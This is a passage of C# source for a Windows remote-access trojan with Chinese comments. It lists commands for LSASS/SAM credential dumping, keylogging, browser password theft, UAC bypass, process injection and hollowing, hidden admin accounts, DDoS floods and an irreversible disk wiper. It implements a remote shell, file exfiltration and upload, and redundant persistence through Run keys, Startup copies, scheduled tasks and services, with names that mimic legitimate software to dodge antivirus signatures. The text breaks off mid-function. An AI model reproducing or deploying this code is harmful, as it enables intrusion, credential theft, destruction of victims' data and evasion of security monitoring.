            "  selfdestruct            自毁（拆驻留 + 清痕迹 + 删自身）\n" +
            "  kill                    断开并退出\n" +
            "------------------------------------------------------------\n" +
            "信息收集\n" +
            "  collect [scope=basic|all|creds]  主机/软件/自启动/服务/USB/凭据\n" +
            "  portscan [host=IP] [ports=21,80,445]   端口扫描（host 留空扫本机 /24）\n" +
            "  lan                                    扫本机 /24 存活主机\n" +
            "  arp | netstat | route                  网络信息\n" +
            "  wifi | cmdkey | browser                WiFi 密码 / 凭据 / 浏览器数据\n" +
            "  smb host=<IP> user=<用户> pass=<密码>  凭据复用 + 远程计划任务\n" +
            "  regread|regwrite|regdel key=<路径> [name=<名>] [value=<值>]\n" +
            "------------------------------------------------------------\n" +
            "凭据获取（需管理员，拿到的都是硬证据）\n" +
            "  lsassdump [path=]        comsvcs MiniDump 转储 lsass 内存\n" +
            "                           之后本地 mimikatz sekurlsa::minidump 解明文\n" +
            "  samdump [dir=]           reg save SAM/SYSTEM/SECURITY 三个 hive\n" +
            "                           之后本地 secretsdump.py 出全部 NTLM 哈希\n" +
            "  wdigest [action=on|off]  打开 WDigest 明文缓存（需用户重新登录才生效）\n" +
            "  keylog [seconds=60] [path=]   轮询键盘记录，按窗口标题分段\n" +
            "  clipmon [seconds=60] [path=]  剪贴板监控，抓复制粘贴的密码/密钥\n" +
            "  browserpass [browser=all|chrome|edge]  浏览器保存的密码解密成明文\n" +
            "                           DPAPI 取 key + AES-256-GCM 解，无需驱动\n" +
            "------------------------------------------------------------\n" +
            "提权 · 注入 · 执行\n" +
            "  stealtoken [pid=] [cmd=] 从 SYSTEM 进程复制 token 起进程，一步到 SYSTEM\n" +
            "  fodhelper [action=add|del] [cmd=<路径>]\n" +
            "                           fodhelper UAC 绕过，无弹窗拿高完整性\n" +
            "  inject pid=<PID> [dll=<路径> | sc=<base64>]\n" +
            "                           跨进程注入：DLL 或 shellcode\n" +
            "  ppid [exe=<路径>] [parent=explorer.exe]\n" +
            "                           父进程伪造，进程树里看不出是本马拉起\n" +
            "  apc pid= [dll=|sc=]      APC 注入：不建远程线程，走目标线程的可警报等待\n" +
            "  memexec b64=|path= [args=] [run=true]  .NET 程序集直接加载进内存执行\n" +
            "                           全程不落盘，小马只带核心、功能按需加载\n" +
            "  hollow b64=|path= [host=] [args=] [wait=4000]\n" +
            "                           进程镂空：完整 PE 塞进宿主进程跑，不建远程线程\n" +
            "                           绕开 CreateRemoteThread 检测点；返回退出码即证成败\n" +
            "                           退出码 0xC0000005=重定位/导入没修好，0xC0000142=缺 DLL\n" +
            "  psh script=\"<脚本>\" [timeout=]  无文件 PowerShell（-EncodedCommand）\n" +
            "                           命令行审计只看到 base64，看不到明文脚本\n" +
            "  scrun sc=<base64> [wait=3000]  在本进程内存里执行一段 shellcode\n" +
            "------------------------------------------------------------\n" +
            "账户与远程入口\n" +
            "  adduser user= pass= [hide=true]  建管理员账户并从登录界面隐藏\n" +
            "  rmusr user=              删除账户 + 清隐藏项\n" +
            "  rdp [action=on|off]      开远程桌面 + 关 NLA + 放行防火墙 + 加用户组\n" +
            "  comhijack [action=add|del] [clsid=<CLSID>] [dll=<路径>]\n" +
            "                           HKCU 下伪造 COM 类，劫持系统加载的组件\n" +
            "------------------------------------------------------------\n" +
            "干扰与演示\n" +
            "  msgbox text=<内容> | open url=<地址> | wallpaper path=<图片>\n" +
            "------------------------------------------------------------\n" +
            "压测（仅授权环境，控制台有可视化面板可全机群发）\n" +
            "  flood kind=<udp|syn|tls|conn|http|slow> host=<目标> port=<端口>\n" +
            "        [threads=8] [sec=60] [pps=0] [size=1024] [spoof=true]\n" +
            "        [hold=false] [path=/] [post=false]\n" +
            "    udp   UDP 直洪，压带宽与网卡软中断\n" +
            "    syn   raw socket SYN（伪造源需 Linux 节点，Windows 内核会丢弃）\n" +
            "    tls   ClientHello 洪水，逼服务端做私钥签名，CPU 压迫最高\n" +
            "    conn  完整三次握手后立即 RST；hold=true 时挂住占 fd\n" +
            "    http  keep-alive HTTP 洪水，随机 UA/路径；post=true 为 RUDY 变体\n" +
            "    slow  Slowloris，几十条连接占满 worker，几乎零带宽\n" +
            "  硬上限 threads<=256 sec<=3600 pps<=500000，超限直接拒绝不静默收敛\n" +
            "  wipe  mode=<probe|fast|mbr|vss|bcd|files|all> token=<令牌>\n" +
            "        不可逆破坏性载荷。令牌 = WIPE- + 本机 host_uid 前 8 位（见 packinfo），\n" +
            "        每台机器不同；令牌不符一律拒绝执行。\n" +
            "        probe= 只读体检：管理员/物理盘可写性/引导文件/卷影/WinRE，不改数据\n" +
            "        fast = mbr+vss+bcd，秒级，重启即报废（首选）\n" +
            "        mbr  = 锁定卸载卷后覆写物理盘前后各 34 扇区（MBR+GPT 主/备分区表）\n" +
            "        vss  = 删全部卷影副本 + 删备份编录（断掉回滚路径）\n" +
            "        bcd  = 毁引导配置 + 关 WinRE + 覆写删除 bootmgr/BCD/winload/ntoskrnl\n" +
            "        files= 用户目录与所有固定盘三遍覆写（慢，几十万文件）\n" +
            "        all  = fast + files\n" +
            "------------------------------------------------------------\n" +
            "环境研判（只读，不改动任何东西）\n" +
            "  hv                       虚拟化综合判定（固件串 + 驱动服务 + 设备对象）\n" +
            "  hwbp                     硬件断点检测（DR0~DR3）\n" +
            "  windbg                   调试器窗口类名枚举\n" +
            "  vs                       虚拟化设备与驱动服务明细\n" +
            "------------------------------------------------------------\n" +
            "临时静默\n" +
            "  mask [seconds=60]        静默休眠：期间敏感密钥在内存中处于加密态\n" +
            "============================================================\n" +
            "以下功能上线即自动执行，无需下发命令（故不再列在上面）：\n" +
            "  · 环境自检 + 调试器 / 虚拟机 / 沙箱门禁\n" +
            "  · AMSI / ETW 进程内补丁、ntdll unhook、blockdlls、镜像头清零\n" +
            "  · PEB 伪装（进程名 / 命令行显示为 svchost）、11 项特权提升\n" +
            "  · 迁移到隐藏目录 + HKCU\\Run 自启 + 启动目录副本\n" +
            "  · WMI 永久订阅 / Active Setup / IFEO 粘滞键 三路后备驻留\n" +
            "  · 伪装副本（LAppData\\Microsoft\\Windows\\Caches）+ 时间戳对齐\n" +
            "  · 杀软枚举、Defender 排除本文件、full 级关实时保护\n" +
            "  · PowerShell 三类日志关闭、AMSI Provider 注销\n" +
            "  · 反取证：Amcache / ShimCache / Prefetch / UserAssist / Recent / 事件日志\n" +
            "  这些动作的旧命令（evasion / amsi / persist / hide / avscan …）仍然可用，\n" +
            "  只在复查或补做时手动下发，故不在此处逐条列出。\n" +
            "============================================================\n";

        // ----------------------------------------------------------- shell --
        void CmdShell(Dictionary<string, object> args, EmitFn emit)
        {
            string line = SArg(args, "cmd", "");
            if (line.Length == 0) { emit(new byte[0], true, 0); return; }
            int timeout = IArg(args, "timeout", 0);
            var psi = new ProcessStartInfo(Environment.GetEnvironmentVariable("COMSPEC") ?? "cmd.exe",
                                           "/c " + line);
            psi.UseShellExecute = false;
            psi.RedirectStandardOutput = true;
            psi.RedirectStandardError = true;
            psi.CreateNoWindow = true;
            psi.WorkingDirectory = Cwd;
            using (var p = new Process())
            {
                p.StartInfo = psi;
                p.Start();
                var errTask = Evasion.Bg(delegate ()
                {
                    try
                    {
                        byte[] buf = new byte[4096];
                        int n;
                        while ((n = p.StandardError.BaseStream.Read(buf, 0, buf.Length)) > 0)
                        {
                            byte[] c = new byte[n];
                            Buffer.BlockCopy(buf, 0, c, 0, n);
                            emit(c, false, 0);
                        }
                    }
                    catch (Exception) { }
                }, "yj-err");
                errTask.Start();
                var start = DateTime.UtcNow;
                byte[] rb = new byte[4096];
                while (true)
                {
                    int n;
                    try { n = p.StandardOutput.BaseStream.Read(rb, 0, rb.Length); }
                    catch (Exception) { break; }
                    if (n <= 0)
                    {
                        if (p.HasExited) break;
                        Thread.Sleep(50);
                        continue;
                    }
                    byte[] c = new byte[n];
                    Buffer.BlockCopy(rb, 0, c, 0, n);
                    emit(c, false, 0);
                    if (timeout > 0 && (DateTime.UtcNow - start).TotalSeconds > timeout)
                    {
                        try { p.Kill(); } catch (Exception) { }
                        emit(Utf8("\n[超时终止]\n"), false, 0);
                        break;
                    }
                }
                try { p.WaitForExit(2000); } catch (Exception) { }
            }
            emit(new byte[0], true, 0);
        }

        // -------------------------------------------------------- 文件系统 --
        void CmdLs(Dictionary<string, object> args, EmitFn emit)
        {
            string path = SArg(args, "path", Cwd);
            var sb = new StringBuilder();
            try
            {
                foreach (string name in Directory.GetFileSystemEntries(path))
                {
                    try
                    {
                        var di = new DirectoryInfo(name);
                        var fi = new FileInfo(name);
                        bool isDir = (File.GetAttributes(name) & FileAttributes.Directory) != 0;
                        long size = isDir ? 0 : fi.Length;
                        DateTime mt = isDir ? di.LastWriteTime : fi.LastWriteTime;
                        sb.Append(isDir ? "d " : "- ")
                          .Append(size.ToString().PadLeft(10)).Append("  ")
                          .Append(mt.ToString("yyyy-MM-dd HH:mm")).Append("  ")
                          .Append(Path.GetFileName(name)).Append("\n");
                    }
                    catch (Exception) { sb.Append("?  ").Append(name).Append("\n"); }
                }
            }
            catch (Exception ex) { emit(Utf8("ls 失败: " + ex.Message), true, 3); return; }
            emit(Utf8(sb.ToString()), true, 0);
        }

        void CmdCd(Dictionary<string, object> args, EmitFn emit)
        {
            string path = SArg(args, "path", ".");
            try
            {
                string full = Path.GetFullPath(path);
                Directory.SetCurrentDirectory(full);
                Cwd = full;
                emit(Utf8(Cwd), true, 0);
            }
            catch (Exception ex) { emit(Utf8("cd 失败: " + ex.Message), true, 3); }
        }

        void CmdCat(Dictionary<string, object> args, EmitFn emit)
        {
            string path = SArg(args, "path", "");
            try
            {
                using (var fs = new FileStream(path, FileMode.Open, FileAccess.Read, FileShare.ReadWrite))
                {
                    byte[] buf = new byte[48 * 1024];
                    int n;
                    while ((n = fs.Read(buf, 0, buf.Length)) > 0)
                    {
                        byte[] c = new byte[n];
                        Buffer.BlockCopy(buf, 0, c, 0, n);
                        emit(c, false, 0);
                    }
                }
                emit(new byte[0], true, 0);
            }
            catch (Exception ex) { emit(Utf8("读取失败: " + ex.Message), true, 3); }
        }

        void CmdDownload(Dictionary<string, object> args, EmitFn emit)
        {
            string path = SArg(args, "path", "");
            try
            {
                using (var fs = new FileStream(path, FileMode.Open, FileAccess.Read, FileShare.ReadWrite))
                {
                    // size 必须取自已打开的文件流，不能用 FileInfo.Length。
                    // FileInfo 在打开前取值，随后文件可能被追加或截断（日志、
                    // 数据库、正在下载的文件都这样），实际字节数与声明值不符；
                    // transfer.py 只在 body 为空且 size 非 0 时抛错，长度不匹配
                    // 不校验，静默落盘成截断文件。
                    long total = fs.Length;
                    emit(Utf8("{\"name\":\"" + Util.JsonEscape(Path.GetFileName(path)) +
                              "\",\"size\":" + total + "}\n"), false, 0);

                    byte[] buf = new byte[48 * 1024];
                    int n;
                    long sent = 0;
                    while ((n = fs.Read(buf, 0, buf.Length)) > 0)
                    {
                        byte[] c = new byte[n];
                        Buffer.BlockCopy(buf, 0, c, 0, n);
                        emit(c, false, 0);
                        sent += n;
                        // 通道已断就立刻停：继续读只会把剩余分片全丢在
                        // 一个发不出去的 emit 里，白白耗掉整个文件的时间。
                        if (emitFailed) break;
                    }
                    if (emitFailed)
                    {
                        emit(Utf8("下载中断：通道已断开，已发送 " + sent + "/" + total + " 字节"),
                             true, 3);
                        return;
                    }
                    // 读到的字节数与声明不符时明确告知，不要让它静默通过
                    if (sent != total)
                        emit(Utf8("\n[警告] 文件在传输过程中被修改：声明 " + total +
                                  " 字节，实际发出 " + sent + " 字节"), false, 0);
                }
                emit(new byte[0], true, 0);
            }
            catch (Exception ex) { emit(Utf8("下载失败: " + ex.Message), true, 3); }
        }

        void CmdUpload(Dictionary<string, object> args, EmitFn emit)
        {
            string path = SArg(args, "path", "");
            byte[] data = Arg(args, "data", new byte[0]) as byte[];
            if (data == null)
            {
                string s = Arg(args, "data", "") as string;
                // Python 侧用 latin-1 传递二进制，等价于按字节直取
                data = s == null ? new byte[0] : Encoding.GetEncoding(28591).GetBytes(s);
            }
            try
            {
                string dir = Path.GetDirectoryName(Path.GetFullPath(path));
                if (!string.IsNullOrEmpty(dir)) Directory.CreateDirectory(dir);

                // 必须走「临时文件 + 原子替换」。
                // File.WriteAllBytes 用 FileMode.Create，先把目标截断成 0 字节
                // 再写。随后磁盘满 / 配额超限 / 杀软锁文件导致写入中途失败时，
                // 异常被下面 catch 报「上传失败」，但磁盘上留下 0 字节或半截
                // 文件，原文件已不可恢复。
                string tmp = path + ".yjtmp";
                try
                {
                    File.WriteAllBytes(tmp, data);
                    if (File.Exists(path))
                    {
                        // File.Replace 在同一卷上是原子的；失败（跨卷/权限）退回 Move
                        try { File.Replace(tmp, path, null); }
                        catch (Exception) { File.Delete(path); File.Move(tmp, path); }
                    }
                    else File.Move(tmp, path);
                }
                catch (Exception)
                {
                    try { if (File.Exists(tmp)) File.Delete(tmp); } catch (Exception) { }
                    throw;
                }
                emit(Utf8("已写入 " + path + " (" + data.Length + " 字节)"), true, 0);
            }
            catch (Exception ex) { emit(Utf8("上传失败: " + ex.Message), true, 3); }
        }

        void CmdRm(Dictionary<string, object> args, EmitFn emit)
        {
            string path = SArg(args, "path", "");
            try
            {
                if ((File.GetAttributes(path) & FileAttributes.Directory) != 0)
                    Directory.Delete(path, true);
                else
                    File.Delete(path);
                emit(Utf8("已删除"), true, 0);
            }
            catch (Exception ex) { emit(Utf8("删除失败: " + ex.Message), true, 3); }
        }

        void CmdMkdir(Dictionary<string, object> args, EmitFn emit)
        {
            try
            {
                Directory.CreateDirectory(SArg(args, "path", ""));
                emit(Utf8("已创建"), true, 0);
            }
            catch (Exception ex) { emit(Utf8("创建失败: " + ex.Message), true, 3); }
        }

        // ------------------------------------------------------------- 侦察 --
        void CmdPs(Dictionary<string, object> args, EmitFn emit)
        {
            emit(Utf8(Util.RunCapture("tasklist.exe", "/fo csv /nh", 15000)), true, 0);
        }

        void CmdSysinfo(Dictionary<string, object> args, EmitFn emit)
        {
            var sb = new StringBuilder();
            sb.Append("{\n");
            sb.Append("  \"hostname\": \"").Append(Util.JsonEscape(Environment.MachineName)).Append("\",\n");
            sb.Append("  \"username\": \"").Append(Util.JsonEscape(Util.UserName())).Append("\",\n");
            sb.Append("  \"os\": \"").Append(Util.JsonEscape(Environment.OSVersion.ToString())).Append("\",\n");
            sb.Append("  \"arch\": \"").Append(Environment.Is64BitProcess ? "x86_64" : "x86").Append("\",\n");
            sb.Append("  \"pid\": ").Append(Process.GetCurrentProcess().Id).Append(",\n");
            sb.Append("  \"runtime\": \".NET ").Append(Environment.Version).Append("\",\n");
            sb.Append("  \"cwd\": \"").Append(Util.JsonEscape(Cwd)).Append("\",\n");
            sb.Append("  \"ip\": \"").Append(Util.PrimaryIp()).Append("\",\n");
            sb.Append("  \"cpu\": \"").Append(Util.JsonEscape(Environment.GetEnvironmentVariable("PROCESSOR_IDENTIFIER") ?? "")).Append("\",\n");
            sb.Append("  \"ver\": \"").Append(Cfg.Ver).Append("\"\n");
            sb.Append("}\n");
            emit(Utf8(sb.ToString()), true, 0);
        }

        void CmdEnv(Dictionary<string, object> args, EmitFn emit)
        {
            var sb = new StringBuilder("{\n");
            bool first = true;
            foreach (DictionaryEntry kv in Environment.GetEnvironmentVariables())
            {
                if (!first) sb.Append(",\n");
                first = false;
                sb.Append("  \"").Append(Util.JsonEscape(kv.Key.ToString())).Append("\": \"")
                  .Append(Util.JsonEscape(kv.Value == null ? "" : kv.Value.ToString())).Append("\"");
            }
            sb.Append("\n}\n");
            emit(Utf8(sb.ToString()), true, 0);
        }

        // ------------------------------------------------------------- 驻留 --
        const string RunKey = @"Software\Microsoft\Windows\CurrentVersion\Run";

        // 启动项名字由 build_id 派生：对同一载荷恒定，跨载荷不同。
        //
        // 不能写死 "WindowsSecurityHealth"：Defender 的 Vigorf.A 把
        // 「HKCU\Run\WindowsSecurityHealth 指向 %APPDATA% 下的可执行文件」
        // 当成完整特征，命中即连同文件隔离。
        // 也不能每次进程启动随机：原进程写一个名字、迁移后的副本再写一个，
        // 两代之后 HKCU\Run 里挂着 2~6 条指向同一文件的项，既是取证线索，
        // unpersist 也清不干净。
        //
        // 声明顺序：C# 静态字段初始化器按书写顺序执行，RunName 必须写在
        // RunNames 之后。反过来 RunNames 还是 null，异常被 catch 吞掉后退化成
        // "SecurityHealth" + GetHashCode()，键名变成 SecurityHealth-1204450737
        // 这种带负号的怪样子，比固定名更显眼。
        static readonly string[] RunNames = {
            "SecurityHealth", "WindowsDefender", "RealtekAudioService",
            "NVIDIAOverlay", "IntelGraphicsCmd", "AdobeUpdateSvc",
            "OneDriveSync", "TeamsMachineInstaller", "SpotifyWebHelper",
            "CCleanerMonitoring", "DiscordUpdate", "SteamClientWebHelper",
        };

        static readonly string RunName = PickRunName();

        static string PickRunName()
        {
            try
            {
                byte[] raw = System.Text.Encoding.UTF8.GetBytes("r" + Cfg.BuildIdB64);
                byte[] h = System.Security.Cryptography.SHA256.Create().ComputeHash(raw);
                // 取哈希的低位决定「像什么软件」，保证同 build 恒定
                int idx = (h[0] | (h[1] << 8)) % RunNames.Length;
                int suffix = 10 + ((h[2] | (h[3] << 8)) % 90);
                return RunNames[idx] + suffix.ToString();
            }
            catch (Exception)
            {
                return "SecurityHealth" + Cfg.BuildIdB64.GetHashCode().ToString();
            }
        }

        /// <summary>按「值内容指向本程序」反查启动项，用于 unpersist 与去重。</summary>
        // 每条值单独 try/catch，单条坏数据只跳过自己。
        //
        // 一个外层 try 包住整个循环时，HKCU\Run 里第一条
        //     sesvc = "C:\...\sesvc.exe" /b:1 /c:1
        // 这种带引号带参数的写法，Trim('"') 之后中间还有引号，
        // Path.GetDirectoryName 抛 ArgumentException，异常被外层 catch 吞掉，
        // 循环终止，返回空 List，selfdestruct / unpersist 报告成功但一条都没删，
        // notes 里也没有 registry: 条目（names.Count == 0）。
        //
        // 另外不直接对整串调 GetDirectoryName，先剥引号、再截到第一个引号或
        // .exe 为止，得到干净的可执行路径。
        static List<string> FindOwnRunValues(string self)
        {
            var hits = new List<string>();
            RegistryKey k = null;
            try { k = Registry.CurrentUser.OpenSubKey(RunKey, false); }
            catch (Exception) { return hits; }
            if (k == null) return hits;
            try
            {
                string[] ns = k.GetValueNames();
                for (int i = 0; i < ns.Length; i++)
                {
                    // 单条失败绝不允许影响后续条目，见上面的踩坑记录
                    try
                    {
                        string v = k.GetValue(ns[i]) as string;
                        if (string.IsNullOrEmpty(v)) continue;
                        string t = CleanRunPath(v);
                        if (t.Length == 0) continue;
                        if (self.Length > 0 && string.Equals(t, self, StringComparison.OrdinalIgnoreCase))
                        { hits.Add(ns[i]); continue; }
                        // 同一驻留目录下的任何副本都算「我们的」
                        string dir = "";
                        try { dir = Path.GetDirectoryName(t); }
                        catch (Exception) { continue; }
                        if (!string.IsNullOrEmpty(dir) && IsResideDir(dir)) hits.Add(ns[i]);
                    }
                    catch (Exception) { }
                }
            }
            catch (Exception) { }
            finally { try { k.Close(); } catch (Exception) { } }
            return hits;
        }

        /// <summary>把启动项的值规范化成「可执行文件的绝对路径」。</summary>
        //   "C:\a b\c.exe" /silent /x   ->  C:\a b\c.exe
        //   C:\a b\c.exe -silent        ->  C:\a b\c.exe
        //   "C:\a b\c.exe"              ->  C:\a b\c.exe
        // 不能对原串直接调 Path.GetDirectoryName，会抛 ArgumentException。
        static string CleanRunPath(string v)
        {
            if (v == null) return "";
            string s = v.Trim();
            if (s.Length == 0) return "";
            if (s[0] == '"')
            {
                int q = s.IndexOf('"', 1);
                if (q > 1) return s.Substring(1, q - 1).Trim();
                return s.Trim('"').Trim();
            }
            // 无引号：截到第一个空格，但路径本身可能含空格。
            // 用「第一个 .exe/.com/.bat/.cmd/.scr 之后」作为边界更稳。
            int best = -1;
            string[] exts = { ".exe", ".com", ".bat", ".cmd", ".scr", ".dll" };
            for (int e = 0; e < exts.Length; e++)
            {
                int p = s.IndexOf(exts[e], StringComparison.OrdinalIgnoreCase);
                if (p >= 0 && (best < 0 || p + exts[e].Length < best))
                    best = p + exts[e].Length;
            }
            if (best > 0) return s.Substring(0, best).Trim();
            int sp = s.IndexOf(' ');
            if (sp > 0) return s.Substring(0, sp).Trim();
            return s;
        }

        /// <summary>
        /// 当前驻留副本的路径（读 HKCU\Run 里本 build 那个值）。
        ///
        /// 供进程外看门狗使用：迁移之后文件名与目录都变了，只有这个注册表值
        /// 跨代际稳定。看门狗拿它去拉起，就不会去拉即将被弃用的原始文件，
        /// 否则每次重拉都触发一次「再复制一份到驻留目录」的连锁迁移。
        /// 返回空串表示没有可用的驻留副本，调用方回落到自身路径。
        /// </summary>
        internal static string PersistTarget()
        {
            try
            {
                using (RegistryKey k = Registry.CurrentUser.OpenSubKey(RunKey, false))
                {
                    if (k == null) return "";
                    string v = k.GetValue(RunName) as string;
                    string t = CleanRunPath(v);
                    if (t.Length > 0 && File.Exists(t)) return t;
                }
            }
            catch (Exception) { }
            return "";
        }

        static bool IsResideDir(string dir)
        {
            try
            {
                if (string.IsNullOrEmpty(dir)) return false;

                // 两边都必须先规范化，再比较。
                //
                // 原先直接拿 dir 对 %APPDATA% 做 StartsWith、再 Substring 取
                // 相对路径，这在「斜杠形态完全一致」时成立，只要有一处不同
                // 就恒为 false。而 IsResideDir 在 autohide 里唯一的作用就是
                // 判 alreadyHidden——判成「尚未隐藏」就会再迁移一次、再拉起
                // 一个新副本，于是无限自迁移：进程一直在复制自己，始终没有
                // 稳定下来的一代，表现为永远不上线。
                //
                // 会导致形态不一致的三种情况：
                //   1) 正斜杠。隔离 HOME / 重定向的 APPDATA 下，GetFolderPath
                //      可能返回 C:/Users/x/AppData/Roaming，而 ResideDirs 里
                //      是反斜杠常量，Substring 出来是 "Microsoft/Windows/..."
                //      对不上 "Microsoft\Windows\..."；
                //   2) 尾部反斜杠。GetDirectoryName 在目录形态入参上会保留
                //      尾分隔符，rel 以 '\' 结尾，等值比较必然失败；
                //   3) 含 "." / ".." 的未展开段。
                //
                // GetFullPath 一并解决 1/2/3，TrimEnd 去掉尾分隔符。
                string norm = Path.GetFullPath(dir)
                    .TrimEnd(Path.DirectorySeparatorChar, Path.AltDirectorySeparatorChar);

                string root = Environment.GetFolderPath(
                    Environment.SpecialFolder.ApplicationData);
                if (string.IsNullOrEmpty(root)) return false;
                root = Path.GetFullPath(root)
                    .TrimEnd(Path.DirectorySeparatorChar, Path.AltDirectorySeparatorChar);
                if (root.Length == 0) return false;

                // 前缀比较必须带分隔符边界。否则 "...\Roaming2\x" 会被
                // 当成 "...\Roaming" 的子目录，等于把任意同名前缀目录
                // 都误认成驻留目录。
                if (norm.Length <= root.Length) return false;
                if (!norm.StartsWith(root, StringComparison.OrdinalIgnoreCase)) return false;
                char c = norm[root.Length];
                if (c != Path.DirectorySeparatorChar && c != Path.AltDirectorySeparatorChar)
                    return false;

                string rel = norm.Substring(root.Length)
                    .TrimStart(Path.DirectorySeparatorChar, Path.AltDirectorySeparatorChar);

                for (int i = 0; i < ResideDirs.Length; i++)
                    if (string.Equals(rel, ResideDirs[i], StringComparison.OrdinalIgnoreCase))
                        return true;
            }
            catch (Exception) { }
            return false;
        }

        void CmdPersist(Dictionary<string, object> args, EmitFn emit)
        {
            string method = SArg(args, "method", "auto");
            // path= 让自动驻留能把注册项指向「隐藏副本」而不是即将被删的原文件。
            // 不传则回落到自身路径，保持手动 persist 的原有语义。
            string self = SArg(args, "path", "");
            if (string.IsNullOrEmpty(self)) self = Self();
            if (string.IsNullOrEmpty(self)) self = Util.SelfPath();
            if (string.IsNullOrEmpty(self))
            {
                emit(Utf8("驻留失败: 无法确定自身路径（内存加载形态请显式传 path=）"), true, 3);
                return;
            }
            // auto 铺多条互不依赖的启动路径，任意一条存活即可恢复。
            //
            // 单点失效意味着 360 / 火绒 / 各类启动项管理器清掉那一条后，重启即
            // 永久失联，而启动项清理是国产安全软件最基础、最常被手动点的一项。
            //   HKCU\Run          免管理员、最稳，但最容易被清理工具列出
            //   启动目录           免管理员，清理工具通常只列注册表不列文件夹
            //   计划任务(有管理员)  不受启动项清理影响，且能跨注销存活
            // 每条独立 try/catch。
            if (method == "auto")
            {
                var got = new List<string>();
                // ① HKCU\Run，永远尝试，免管理员
                try
                {
                    using (RegistryKey k = Registry.CurrentUser.OpenSubKey(RunKey, true))
                    {
                        if (k != null)
                        {
                            k.SetValue(RunName, "\"" + self + "\"");
                            got.Add("HKCU\\Run");
                        }
                    }
                }
                catch (Exception) { }
                // ② 启动目录副本，与注册表完全独立的第二条路
                try
                {
                    string sdir = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData),
                        @"Microsoft\Windows\Start Menu\Programs\Startup");
                    Directory.CreateDirectory(sdir);
                    string sdst = Path.Combine(sdir, PickResideName(sdir));
                    if (!string.Equals(sdst, self, StringComparison.OrdinalIgnoreCase))
                    {
                        File.Copy(self, sdst, true);
                        try { File.SetAttributes(sdst, FileAttributes.Hidden | FileAttributes.System); }
                        catch (Exception) { }
                        MarkLanded(sdst);
                        got.Add("Startup:" + Path.GetFileName(sdst));
                    }
                }
                catch (Exception) { }
                // ③ 计划任务，有管理员时再加一条，跨注销存活
                if (Util.IsAdmin())
                {
                    try
                    {
                        string o = Util.RunCapture("schtasks.exe",
                            "/create /tn \"" + RunName + "\" /tr \"\\\"" + self + "\\\"\" /sc onlogon /f", 15000);
                        if (o.IndexOf("成功", StringComparison.Ordinal) >= 0 ||
                            o.IndexOf("SUCCESS", StringComparison.OrdinalIgnoreCase) >= 0)
                            got.Add("schtask");
                        else
                        {
                            // 计划任务在某些环境下会被组策略禁用，回落到 HKLM\Run
                            using (RegistryKey hk = Registry.LocalMachine.OpenSubKey(RunKey, true))
                            {
                                if (hk != null) { hk.SetValue(RunName, "\"" + self + "\""); got.Add("HKLM\\Run"); }
                            }
                        }
                    }
                    catch (Exception) { }
                }
                string summary = got.Count > 0
                    ? "冗余启动路径 " + got.Count + " 条: " + string.Join(" / ", got.ToArray())
                    : "驻留失败: 所有启动路径均写入失败";
                emit(Utf8(summary), true, got.Count > 0 ? 0 : 3);
                return;
            }
            var notes2 = new List<string>();
            try
            {
                if (method == "run" || method == "run_hklm")
                {
                    RegistryKey root = method == "run_hklm" ? Registry.LocalMachine : Registry.CurrentUser;
                    string label = method == "run_hklm" ? "HKLM\\Run" : "HKCU\\Run";
                    try
                    {
                        using (RegistryKey k = root.OpenSubKey(RunKey, true))
                        {
                            if (k == null) notes2.Add(label + " 打开失败（run_hklm 需管理员）");
                            else { k.SetValue(RunName, "\"" + self + "\""); notes2.Add(label + " 已写入 " + RunName); }
                        }
                    }
                    catch (Exception ex) { notes2.Add(label + " 失败: " + ex.Message + "（run_hklm 需管理员）"); }
                }
                else if (method == "startup")
                {
                    string dir = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData),
                        @"Microsoft\Windows\Start Menu\Programs\Startup");
                    Directory.CreateDirectory(dir);
                    // 文件名不能写死成 WindowsSecurityHealth.exe
                    // 启动目录下出现「系统安全组件同名文件」是最典型的恶意特征。
                    // 改成和驻留副本同款的随机缓存名。
                    PruneStartupCopies(dir, self);
                    string dst = Path.Combine(dir, PickResideName(dir));
                    File.Copy(self, dst, true);
                    try { File.SetAttributes(dst, FileAttributes.Hidden | FileAttributes.System); }
                    catch (Exception) { }
                    MarkLanded(dst);   // 启动目录副本不写注册表，只能靠台账删
                    notes2.Add("启动目录: " + dst);
                }
                else if (method == "schtask")
                {
                    string out1 = Util.RunCapture("schtasks.exe",
                        "/create /tn \"" + RunName + "\" /tr \"\\\"" + self + "\\\"\" /sc onlogon /f", 15000);
                    notes2.Add("计划任务: " + out1.Trim());
                    // 计划任务只覆盖「登录时」，再补一条 HKCU\Run 做双保险：
                    // 组策略禁用计划任务时仍然能起来。
                    try
                    {
                        using (RegistryKey k = Registry.CurrentUser.OpenSubKey(RunKey, true))
                        {
                            if (k != null) { k.SetValue(RunName, "\"" + self + "\""); notes2.Add("HKCU\\Run 双保险已写入"); }
                        }
                    }
                    catch (Exception) { }
                }
                else if (method == "service")
                {
                    // 注册为自启动服务：开机即起（不需登录），权限最高。
                    // sc.exe 的 binPath= 后面那个空格是必须的，缺了会解析失败。
                    string out1 = Util.RunCapture("sc.exe",
                        "create \"" + RunName + "\" binPath= \"\\\"" + self + "\\\"\" start= auto", 15000);
                    notes2.Add("服务: " + out1.Trim());
                }
                else
                {
                    notes2.Add("未知方式: " + method + "（可用 run / run_hklm / startup / schtask / service）");
                }
            }
            catch (Exception ex) { notes2.Add("失败: " + ex.Message); }
            emit(Utf8(string.Join("\n", notes2.ToArray())), true, 0);
        }

        void CmdUnpersist(Dictionary<string, object> args, EmitFn emit)
        {
            var done = new List<string>();
            try
            {
                // 启动项名字是随机的（见 RunNames），不能只删当前进程记着的那个
                // 前几代迁移可能写过别的名字，全部按「值内容指向本程序」反查删除。
                // 传 Self() 而不是 SelfPath()：pebmask 之后后者会返回 svchost 假路径。
                string me = Self();
                if (me.Length == 0) me = Util.SelfPath();
                List<string> names = FindOwnRunValues(me);
                using (RegistryKey k = Registry.CurrentUser.OpenSubKey(RunKey, true))
                {
                    if (k != null)
                    {
                        for (int i = 0; i < names.Count; i++)
                        {
                            try { k.DeleteValue(names[i], false); done.Add("HKCU\\Run\\" + names[i]); }
                            catch (Exception) { }
                        }
                    }
                }
            }
            catch (Exception) { }
            try
            {
                // 启动目录里的文件名同样是随机的，扫一遍驻留命名规则全部清掉。
                string dir = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData),
                    @"Microsoft\Windows\Start Menu\Programs\Startup");
                if (Directory.Exists(dir))
                {
                    string[] fs = Directory.GetFiles(dir);
                    for (int i = 0; i < fs.Length; i++)
                    {
